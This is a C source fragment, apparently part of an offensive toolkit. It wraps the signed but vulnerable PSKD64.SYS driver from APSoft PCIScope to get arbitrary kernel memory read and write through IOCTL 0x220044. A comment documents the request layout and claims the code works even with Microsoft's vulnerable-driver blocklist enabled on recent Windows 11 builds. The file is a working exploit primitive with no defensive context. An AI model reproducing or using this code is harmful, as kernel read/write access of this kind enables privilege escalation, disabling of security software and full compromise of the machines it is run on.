// PSKD64.SYS (APSoft PCIScope) - \\.\PSKD64 - arbitrary kernel VA read/write.
// IOCTL 0x220044, request = 0xC0-byte header + data at 0xC0.
//   +0x00 opcode = 1
//   +0x2C sub-opcode (0x701E = read, 0x701F = write)
//   +0x34 total request size
//   +0x94 address space (1 = memory)
//   +0x95 granularity (1/2/4/8)
//   +0x9C physical address (when VA mode = 0)
//   +0xA4 virtual address (VA mode)
//   +0xAC transfer length
//   +0xC0 data
// Works with the Microsoft vulnerable driver blocklist enabled (HA load on Win11 26100+).

#define PSKD_IOCTL   0x220044
#define PSKD_HDR     0xC0
#define PSKD_SUB_RD  0x701E
#define PSKD_SUB_WR  0x701F

__forceinline BOOL PskdXfer(HANDLE h, UINT64 addr, VOID* buf, DWORD sz, BOOL isRead, DWORD gran) {
    if (!h || h == INVALID_HANDLE_VALUE || !buf || !sz) return FALSE;
    if (gran != 1 && gran != 2 && gran != 4 && gran != 8) gran = 4;
    DWORD total = PSKD_HDR + sz;
    BYTE* req = (BYTE*)LocalAlloc(LPTR, total);
    if (!req) return FALSE;
    *(DWORD*)(req + 0x00) = 1;
    *(DWORD*)(req + 0x2C) = isRead ? PSKD_SUB_RD : PSKD_SUB_WR;
    *(DWORD*)(req + 0x34) = total;
    req[0x94] = 1;
    req[0x95] = (BYTE)gran;
    *(UINT64*)(req + 0x9C) = 0;
    *(UINT64*)(req + 0xA4) = addr;
    *(DWORD*)(req + 0xAC) = sz;
    if (!isRead) __movsb(req + PSKD_HDR, (PBYTE)buf, sz);
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, PSKD_IOCTL, req, total, req, total, &ret, NULL) != FALSE;
    if (ok && isRead) __movsb((PBYTE)buf, req + PSKD_HDR, sz);
    LocalFree(req);
    return ok;
}

__forceinline BOOL PskdOpenDevice(HANDLE* hDev) {
    for (INT i = 0; i < 3; i++) {
        *hDev = CreateFileA("\\\\.\\PSKD64", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (*hDev != INVALID_HANDLE_VALUE) return TRUE;
        Sleep(500);
    }
    return FALSE;
}

__forceinline VOID PskdCloseDevice(HANDLE* hDev) {
    if (*hDev != INVALID_HANDLE_VALUE) {
        CloseHandle(*hDev);
        *hDev = INVALID_HANDLE_VALUE;
    }
}

__declspec(noinline) BOOL PskdRead64(HANDLE h, UINT64 addr, DWORD64* val) {
    return PskdXfer(h, addr, val, 8, TRUE, 8);
}

__declspec(noinline) BOOL PskdWrite64(HANDLE h, UINT64 addr, DWORD64 val) {
    return PskdXfer(h, addr, &val, 8, FALSE, 8);
}
